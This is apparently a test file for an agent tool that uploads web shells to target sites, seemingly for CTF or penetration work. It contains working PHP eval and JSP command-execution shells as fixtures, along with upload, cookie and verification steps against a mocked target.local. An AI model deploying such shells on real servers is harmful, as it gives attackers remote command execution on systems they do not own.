import { afterAll, afterEach, beforeAll, expect, mock, test } from "bun:test"
import type { ExtensionContext } from "@mariozechner/pi-coding-agent"
import { tmpdir } from "os"
import { join } from "path"
import { mkdtempSync, rmSync } from "fs"

let payloadDir: string
const originalFetch = globalThis.fetch

beforeAll(() => {
    payloadDir = mkdtempSync(join(tmpdir(), "tch-webshell-"))
    process.env.TCH_PAYLOADS_DIR = payloadDir
    const shellBytes = new TextEncoder().encode("<?php @eval($_POST['cmd']); ?>")
    // sync write via Bun.file().writer-equivalent: use node fs.writeFileSync through Bun.write
    Bun.write(join(payloadDir, "godzilla.php"), shellBytes)
})

afterAll(() => {
    delete process.env.TCH_PAYLOADS_DIR
    globalThis.fetch = originalFetch
    rmSync(payloadDir, { recursive: true, force: true })
})

afterEach(() => {
    globalThis.fetch = originalFetch as unknown as typeof fetch
})

const ctx = { cwd: process.cwd() } as unknown as ExtensionContext

/** 安全提取 content[0].text —— content 是 TextContent | ImageContent 联合。 */
function firstText(result: { content: Array<{ type?: string; text?: unknown }> }): string {
    const entry = result.content[0]
    return entry?.type === "text" && typeof entry.text === "string" ? entry.text : ""
}

test("upload_webshell posts multipart form-data with payload file and renders status", async () => {
    const { uploadWebshellTool } = await import("./upload-webshell")

    const fetchMock = mock(async (url: string, init?: RequestInit) => {
        // Inspect multipart body by parsing it back through a Request
        const req = new Request(url, init)
        const fd = await req.formData()
        const file = fd.get("file") as File
        expect(file).toBeInstanceOf(File)
        expect(file.name).toBe("godzilla.php")
        expect(await file.text()).toBe("<?php @eval($_POST['cmd']); ?>")
        return new Response("upload ok", { status: 200, headers: { "Content-Type": "text/plain" } })
    })
    globalThis.fetch = fetchMock as unknown as typeof fetch

    const result = await uploadWebshellTool.execute(
        "tc-1",
        { target_url: "http://target.local/upload.php", payload: "godzilla.php" },
        undefined,
        undefined,
        ctx,
    )

    expect(fetchMock).toHaveBeenCalledTimes(1)
    const text = firstText(result)
    expect(text).toContain("upload_webshell → POST http://target.local/upload.php")
    expect(text).toContain("status: 200")
    expect(text).toContain("godzilla.php")
    expect(text).toContain("upload ok")
})

test("upload_webshell respects custom field_name and filename override", async () => {
    const { uploadWebshellTool } = await import("./upload-webshell")

    const fetchMock = mock(async (url: string, init?: RequestInit) => {
        const req = new Request(url, init)
        const fd = await req.formData()
        const file = fd.get("upfile") as File
        expect(file.name).toBe("shell.php")
        return new Response("", { status: 200 })
    })
    globalThis.fetch = fetchMock as unknown as typeof fetch

    await uploadWebshellTool.execute(
        "tc-2",
        { target_url: "http://target.local/upload.php", payload: "godzilla.php", field_name: "upfile", filename: "shell.php" },
        undefined,
        undefined,
        ctx,
    )
    // assertions are in the mock; if they fail the tool call rejects
})

test("upload_webshell adds extra_fields and Cookie header from cookies", async () => {
    const { uploadWebshellTool } = await import("./upload-webshell")

    const fetchMock = mock(async (url: string, init?: RequestInit) => {
        const req = new Request(url, init)
        const fd = await req.formData()
        expect(fd.get("csrf")).toBe("abc123")
        expect(req.headers.get("Cookie")).toBe("session=xyz")
        return new Response("", { status: 302 })
    })
    globalThis.fetch = fetchMock as unknown as typeof fetch

    const result = await uploadWebshellTool.execute(
        "tc-3",
        {
            target_url: "http://target.local/upload.php",
            payload: "godzilla.php",
            extra_fields: { csrf: "abc123" },
            cookies: { session: "xyz" },
        },
        undefined,
        undefined,
        ctx,
    )
    expect(result.details.status).toBe(302)
})

test("upload_webshell verify_marker hit reports verified=true", async () => {
    const { uploadWebshellTool } = await import("./upload-webshell")

    let call = 0
    const fetchMock = mock(async (url: RequestInfo | URL) => {
        call++
        const urlStr = url.toString()
        if (urlStr.includes("/upload.php")) {
            return new Response("uploaded", { status: 200 })
        }
        // verify GET to /shells/godzilla.php
        return new Response("hello-from-shell", { status: 200 })
    })
    globalThis.fetch = fetchMock as unknown as typeof fetch

    const result = await uploadWebshellTool.execute(
        "tc-4",
        {
            target_url: "http://target.local/upload.php",
            payload: "godzilla.php",
            verify_url: "http://target.local/shells/godzilla.php",
            verify_marker: "hello-from-shell",
        },
        undefined,
        undefined,
        ctx,
    )

    expect(call).toBe(2)
    expect(result.details.verified).toBe(true)
    expect(firstText(result)).toContain("✅ marker hit")
})

test("upload_webshell verify_marker miss reports verified=false", async () => {
    const { uploadWebshellTool } = await import("./upload-webshell")

    const fetchMock = mock(async (url: RequestInfo | URL) => {
        const urlStr = url.toString()
        if (urlStr.includes("/upload.php")) return new Response("ok", { status: 200 })
        return new Response("404 not found", { status: 404 })
    })
    globalThis.fetch = fetchMock as unknown as typeof fetch

    const result = await uploadWebshellTool.execute(
        "tc-5",
        {
            target_url: "http://target.local/upload.php",
            payload: "godzilla.php",
            verify_url: "http://target.local/shells/godzilla.php",
            verify_marker: "hello-from-shell",
        },
        undefined,
        undefined,
        ctx,
    )

    expect(result.details.verified).toBe(false)
    expect(firstText(result)).toContain("❌ marker not found")
})

test("upload_webshell rejects payload name with path separators", async () => {
    const { uploadWebshellTool } = await import("./upload-webshell")
    await expect(
        uploadWebshellTool.execute(
            "tc-6",
            { target_url: "http://target.local/upload.php", payload: "../etc/passwd" },
            undefined,
            undefined,
            ctx,
        ),
    ).rejects.toThrow(/basename/)
})

test("upload_webshell errors on non-existent payload", async () => {
    const { uploadWebshellTool } = await import("./upload-webshell")
    await expect(
        uploadWebshellTool.execute(
            "tc-7",
            { target_url: "http://target.local/upload.php", payload: "nope.php" },
            undefined,
            undefined,
            ctx,
        ),
    ).rejects.toThrow(/不存在于 payload 库|或 workspace/)
})

// ── workspace 回退：用户从 Solver 面板传的文件落在 /root/workspace ──

test("upload_webshell falls back to solver workspace when /payloads misses", async () => {
    const { uploadWebshellTool } = await import("./upload-webshell")

    const wsDir = mkdtempSync(join(tmpdir(), "tch-webshell-ws-"))
    process.env.TCH_SOLVER_WORKSPACE = wsDir
    try {
        const jspBytes = new TextEncoder().encode("<%Runtime.getRuntime().exec(request.getParameter(\"c\"));%>")
        Bun.write(join(wsDir, "cmd.jsp"), jspBytes)

        const fetchMock = mock(async (url: string, init?: RequestInit) => {
            const req = new Request(url, init)
            const fd = await req.formData()
            const file = fd.get("file") as File
            expect(file.name).toBe("cmd.jsp")
            expect(await file.text()).toBe(new TextDecoder().decode(jspBytes))
            return new Response("uploaded", { status: 200 })
        })
        globalThis.fetch = fetchMock as unknown as typeof fetch

        const result = await uploadWebshellTool.execute(
            "tc-ws-1",
            { target_url: "http://target.local/upload", payload: "cmd.jsp" },
            undefined,
            undefined,
            ctx,
        )

        expect(result.details.upload_filename).toBe("cmd.jsp")
        expect(result.details.uploaded_bytes).toBe(jspBytes.byteLength)
    } finally {
        delete process.env.TCH_SOLVER_WORKSPACE
        rmSync(wsDir, { recursive: true, force: true })
    }
})

test("upload_webshell prefers /payloads over workspace when both have the file", async () => {
    const { uploadWebshellTool } = await import("./upload-webshell")

    const wsDir = mkdtempSync(join(tmpdir(), "tch-webshell-ws-2-"))
    process.env.TCH_SOLVER_WORKSPACE = wsDir
    try {
        // workspace 里放一个"假" shell，payloads 里 godzilla.php 是真内容
        Bun.write(join(wsDir, "godzilla.php"), new TextEncoder().encode("FAKE-WORKSPACE-CONTENT"))

        const fetchMock = mock(async (url: string, init?: RequestInit) => {
            const req = new Request(url, init)
            const fd = await req.formData()
            const file = fd.get("file") as File
            // 必须是 payloads 里那份，不是 workspace 的假内容
            expect(await file.text()).toBe("<?php @eval($_POST['cmd']); ?>")
            return new Response("ok", { status: 200 })
        })
        globalThis.fetch = fetchMock as unknown as typeof fetch

        await uploadWebshellTool.execute(
            "tc-ws-2",
            { target_url: "http://target.local/upload.php", payload: "godzilla.php" },
            undefined,
            undefined,
            ctx,
        )
        // assertion 在 mock 里；失败则 execute reject
    } finally {
        delete process.env.TCH_SOLVER_WORKSPACE
        rmSync(wsDir, { recursive: true, force: true })
    }
})
